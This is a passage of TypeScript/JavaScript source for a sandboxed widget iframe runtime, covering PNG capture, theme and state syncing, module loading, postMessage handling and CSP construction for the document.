  pre.style.cssText = 'color:#f87171;font:12px/1.4 ui-monospace,monospace;padding:8px;white-space:pre-wrap;';
  root.appendChild(pre);
  parent.postMessage({ __nexow:true, type:'error', message: String(err && err.message || err) }, '*');
}
// Snapshot the rendered widget (#root) to a PNG so the host can offer "Download
// image". The opaque-origin sandbox means the host can't read our DOM, so the
// capture must run HERE and the pixels are posted back out. html-to-image is
// pulled from the same CDN widgets use for their own libs; skipFonts avoids the
// @font-face fetches the CSP's connect-src:'none' would block (system fonts
// render fine). pixelRatio bakes in devicePixelRatio × the widget's zoom so the
// image matches what's on screen. Canvas-backed charts are inlined by the lib.
//
// html-to-image inlines <img> by fetch()-ing their src. The iframe is opaque-origin
// (no allow-same-origin) AND connect-src is 'none', so EVERY http(s) fetch fails —
// including our own image proxy and the asset CDNs that img-src allows for display.
// Only data:/blob: URLs can be inlined without a network round-trip; skip the rest
// so a widget that used a raw external <img> (or even a legitimate ctx.image() URL)
// does not spam "Refused to connect because it violates ... connect-src 'none'".
function captureUrlAllowed(url){
  if (!url) return true;
  var s = String(url);
  return s.startsWith('data:') || s.startsWith('blob:');
}
function captureNodeAllowed(node){
  var t = node && node.tagName;
  if (!t) return true;
  if (t === 'IFRAME' || t === 'VIDEO' || t === 'AUDIO' || t === 'OBJECT' || t === 'EMBED') return false;
  if (t === 'IMG' || t === 'SOURCE' || t === 'USE' || t === 'IMAGE') {
    var src = node.currentSrc || node.src || (node.href && (node.href.baseVal || node.href)) || '';
    if (src && !captureUrlAllowed(src)) return false;
  }
  return true;
}
async function capture(reqId, opts){
  const root = document.getElementById('root');
  try {
    const mod = await import('https://esm.sh/html-to-image@1');
    const toPng = mod.toPng || (mod.default && mod.default.toPng);
    if (typeof toPng !== 'function') throw new Error('html-to-image unavailable');
    var w = root.offsetWidth || 1, h = root.offsetHeight || 1;
    var reqPr = (opts && opts.pixelRatio) || 1;
    // HARD memory guard: cap the output raster so a large widget or high-DPR
    // capture can never allocate a canvas big enough to OOM (and crash / close)
    // the renderer. Both the requested ratio AND the source area are bounded.
    var MAX_PIXELS = 4194304; // 2048*2048
    var prByArea = Math.sqrt(MAX_PIXELS / (w * h));
    var pr = Math.max(0.1, Math.min(reqPr, prByArea, 3));
    const dataUrl = await toPng(root, {
      pixelRatio: pr,
      backgroundColor: (opts && opts.backgroundColor) || undefined,
      skipFonts: true,
      cacheBust: false,
      // Skip nodes html-to-image can't safely rasterize, and media whose URL
      // would force a connect-src-blocked fetch (see captureUrlAllowed).
      filter: captureNodeAllowed
    });
    parent.postMessage({ __nexow:true, type:'capture:result', reqId, dataUrl, width: w, height: h }, '*');
  } catch(err){
    parent.postMessage({ __nexow:true, type:'capture:result', reqId, error: String(err && err.message || err) }, '*');
  }
}
// Persisted runtime state. boot() seeds it from the init message; setState merges
// in place (so ctx.state never goes stale) and forwards the whole object up to the
// host, which debounces the write to IndexedDB.
let widgetState = {};
function setState(patch){ if(patch && typeof patch === 'object'){ Object.assign(widgetState, patch); parent.postMessage({ __nexow:true, type:'state:set', state: widgetState }, '*'); } }
// Live theme. boot() seeds it; a 'theme:update' message mutates it IN PLACE (so a
// widget reading ctx.theme later sees current colors) and fires onThemeChange
// callbacks so widgets can repaint without the iframe being rebuilt.
let currentTheme = {}; let themeCbs = [];
// Callbacks fired when the widget's screen is shown again after being paused
// off-screen — see the host bridge's resumeData() and ctx.onResume.
let resumeCbs = [];
function setTheme(t){ for (const k in currentTheme) delete currentTheme[k]; if (t && typeof t === 'object') Object.assign(currentTheme, t); }
// The host's own origin, seeded from the init message. Static for the iframe's
// whole lifetime (does not change on a code regeneration), so it lives outside
// boot() rather than being re-threaded through it every time.
let appOrigin = '';
function ctxImage(url){ return appOrigin + '/api/connections/image?u=' + encodeURIComponent(url == null ? '' : String(url)); }
function ctxVideo(url){ return appOrigin + '/api/connections/video?u=' + encodeURIComponent(url == null ? '' : String(url)); }
// A URL TEMPLATE (literal {z}/{x}/{y} tokens, not substituted here) — Leaflet's
// L.tileLayer() does the per-tile substitution itself. The key never appears here:
// it's attached server-side by /api/maps/tile. 'dark' rides along as a flag, not a
// style id — the sandbox never learns the actual dark-variant id, the tile proxy
// resolves it (see DARK_STYLE_VARIANT server-side).
function ctxMapTileUrl(style){ return appOrigin + '/api/maps/tile?z={z}&x={x}&y={y}&style=' + encodeURIComponent(style || 'streets-v2') + (currentTheme.dark ? '&dark=1' : ''); }
var map = {
  tileUrl: ctxMapTileUrl,
  attribution: '© Google'
};
function hasWidgetExport(body){ return /export\\s+(?:async\\s+)?function\\s+render\\b|export\\s+(?:const|let|var)\\s+render\\b|export\\s*\\{[^}]*\\brender\\b[^}]*\\}/.test(body); }
function hasLinkExport(body){ return /export\\s+(?:async\\s+)?function\\s+connect\\b|export\\s+(?:const|let|var)\\s+connect\\b|export\\s*\\{[^}]*\\bconnect\\b[^}]*\\}/.test(body); }
function hasRunnableExport(body, mode){ return mode === 'link' ? hasLinkExport(body) : hasWidgetExport(body); }
function cleanModuleCode(raw, mode){
  let code = String(raw || '').trim();
  const full = code.match(/^\`\`\`[a-zA-Z0-9_-]*[ \\t]*\\r?\\n([\\s\\S]*?)\\r?\\n?\`\`\`$/);
  if (full && full[1] !== undefined) return full[1].trim();
  const fences = [];
  const fenceRe = /(?:^|\\r?\\n)\`\`\`([a-zA-Z0-9_-]*)[ \\t]*\\r?\\n([\\s\\S]*?)\\r?\\n?\`\`\`/g;
  let match;
  while ((match = fenceRe.exec(code))) {
    const body = String(match[2] || '').trim();
    if (body) fences.push({ lang: String(match[1] || '').toLowerCase(), body });
  }
  if (fences.length) {
    const jsLangs = new Set(['', 'js', 'jsx', 'javascript', 'mjs', 'ts', 'tsx', 'typescript']);
    const selected = fences.find((f) => hasRunnableExport(f.body, mode)) || fences.find((f) => jsLangs.has(f.lang)) || fences[0];
    return selected.body.trim();
  }
  const lines = code.split(/\\r?\\n/);
  const firstModuleLine = lines.findIndex((line) => /^\\s*(?:import\\s|export\\s|const\\s|let\\s|var\\s|async\\s+function\\s|function\\s|class\\s)/.test(line));
  if (firstModuleLine > 0) {
    const candidate = lines.slice(firstModuleLine).join('\\n').trim();
    if (hasRunnableExport(candidate, mode)) return candidate;
  }
  return code;
}
async function boot(code, theme, mode, state, user){
  cleanups.forEach(fn => { try{ fn(); }catch(e){} }); cleanups = [];
  busHandlers.clear(); linkHandlers.A.clear(); linkHandlers.B.clear();
  // Room handler registries reset with the module; the host resets its own
  // "widget wants room deliveries" flag on each 'ready', so the next handler
  // registration re-sends room:subscribe.
  roomEventHandlers.clear(); roomChangeHandlers = []; roomMemberHandlers = []; roomSubscribed = false;
  themeCbs = []; resumeCbs = []; setTheme(theme);
  widgetState = (state && typeof state === 'object') ? state : {};
  const root = document.getElementById('root'); root.innerHTML='';
  try {
    // data: URL module import — works inside an opaque-origin sandboxed iframe
    // (blob: URLs are unreliable there). The module may still import() CDN libs.
    const moduleCode = cleanModuleCode(code, mode);
    const url = 'data:text/javascript;charset=utf-8,' + encodeURIComponent(moduleCode);
    const mod = await import(url);
    if (mode === 'link') {
      if (typeof mod.connect !== 'function') throw new Error('Link module has no connect() export');
      const ctx = {
        fromA: (t, cb) => linkOn('A', t, cb), fromB: (t, cb) => linkOn('B', t, cb),
        toA: (t, p) => linkSend('A', t, p), toB: (t, p) => linkSend('B', t, p),
        onCleanup: (fn) => cleanups.push(fn)
      };
      await mod.connect(ctx);
    } else {
      if (typeof mod.render !== 'function') throw new Error('Widget module has no render() export');
      const onThemeChange = (cb) => { if (typeof cb === 'function') themeCbs.push(cb); return () => { const i = themeCbs.indexOf(cb); if (i >= 0) themeCbs.splice(i, 1); }; };
      const onResume = (cb) => { if (typeof cb === 'function') resumeCbs.push(cb); return () => { const i = resumeCbs.indexOf(cb); if (i >= 0) resumeCbs.splice(i, 1); }; };
      const ctx = { mount: root, data, embed, store, theme: currentTheme, onThemeChange, onResume, state: widgetState, setState, emit: busEmit, on: busOn, onCleanup: (fn) => cleanups.push(fn), image: ctxImage, video: ctxVideo, map, user: (user && typeof user === 'object') ? user : null, usage, room, wallet };
      await mod.render(ctx);
    }
  } catch(err){ showError(err); }
}
window.addEventListener('message', (e) => {
  const m = e.data; if(!m || m.__nexow !== true) return;
  if (m.type === 'init') { appOrigin = typeof m.appOrigin === 'string' ? m.appOrigin : ''; boot(m.code, m.theme, m.mode, m.state, m.user); }
  else if (m.type === 'capture:request'){ capture(m.reqId, m.opts); }
  else if (m.type === 'theme:update'){ setTheme(m.theme); themeCbs.forEach(cb => { try{ cb(currentTheme); }catch(e){ console.error(e); } }); }
  else if (m.type === 'data:pause'){ setRafPaused(true); }
  else if (m.type === 'data:resume'){ setRafPaused(false); resumeCbs.forEach(cb => { try{ cb(); }catch(e){ console.error(e); } }); }
  else if (m.type === 'data:response' || m.type === 'embed:response' || m.type === 'store:response' || m.type === 'usage:response' || m.type === 'room:response' || m.type === 'wallet:response'){ const p = pending.get(m.reqId); if(!p) return; pending.delete(m.reqId); m.error ? p.reject(new Error(m.error)) : p.resolve(m.result); }
  // A terminal subscription error is delivered TO THE WIDGET as cb(null, error), not just
  // logged. It used to dead-end in console.error, so a widget that only subscribes (no
  // history() call) had no way to learn its stream had died: it rendered blank forever with
  // no user-visible cause, and could not show the "Connect <provider>" message the codegen
  // prompt asks it to. The second argument is additive, so existing one-arg callbacks are
  // unaffected — they simply keep ignoring it.
  else if (m.type === 'data:tick'){ const cb = subs.get(m.subId); if(!cb) return; if (m.error){ subs.delete(m.subId); try { cb(null, { message: String(m.error) }); } catch(e){ console.error(e); } console.error('Live data subscription failed: ' + m.error); } else cb(m.candle); }
  else if (m.type === 'bus:deliver'){ busDeliver(m.topic, m.payload); }
  else if (m.type === 'room:deliver'){ roomDeliver(m); }
  else if (m.type === 'link:in'){ linkIn(m.from, m.topic, m.payload); }
});
window.addEventListener('pointerdown', () => {
  parent.postMessage({ __nexow:true, type:'focus' }, '*');
});
window.addEventListener('keydown', (e) => {
  const t = e.target;
  if (t instanceof HTMLInputElement || t instanceof HTMLTextAreaElement || (t && t.isContentEditable)) return;
  parent.postMessage({ __nexow:true, type:'keydown', key: e.key, altKey: e.altKey, shiftKey: e.shiftKey, metaKey: e.metaKey, ctrlKey: e.ctrlKey }, '*');
  if (!e.metaKey && !e.ctrlKey && !e.altKey && ['e','f','h','l','backspace'].includes(e.key.toLowerCase())) e.preventDefault();
});
window.addEventListener('contextmenu', (e) => {
  e.preventDefault();
  parent.postMessage({ __nexow:true, type:'contextmenu', x: e.clientX, y: e.clientY }, '*');
});
parent.postMessage({ __nexow:true, type:'ready' }, '*');
<\/script></body></html>`

// Cached: the srcdoc string keys iframe identity in the runtimes, so it must be
// stable across calls within a session.
let _appSrcdoc: string | null = null

/**
 * The sandbox document with the app's own origin(s) allowed in BOTH img-src and
 * media-src:
 * - the Supabase storage origin, so a dropped-image widget (imageWidgetCode) can
 *   display the file it just uploaded there;
 * - the app's own origin, so ctx.image(url)/ctx.video(url) — which route through
 *   /api/connections/image and /api/connections/video on THIS origin — actually
 *   load. window is guarded because this module is also imported by unit tests
 *   with no DOM.
 * Falls back to the static SANDBOX_SRCDOC when neither is reachable.
 */
export function sandboxSrcdoc(): string {
  if (_appSrcdoc) return _appSrcdoc
  let extra = ''
  try {
    // Lazy + guarded: this module is imported by unit tests with no Nuxt app.
    const url = (useRuntimeConfig().public as { supabase?: { url?: string } }).supabase?.url
    if (typeof url === 'string' && url) extra += ` ${new URL(url).origin}`
  } catch {
    // Outside a Nuxt app context — the static doc is the right answer there.
  }
  if (typeof window !== 'undefined' && window.location?.origin) {
    extra += ` ${window.location.origin}`
  }
  _appSrcdoc = extra ? SANDBOX_SRCDOC.replace(SANDBOX_CSP, sandboxCsp(extra)) : SANDBOX_SRCDOC
  return _appSrcdoc
}
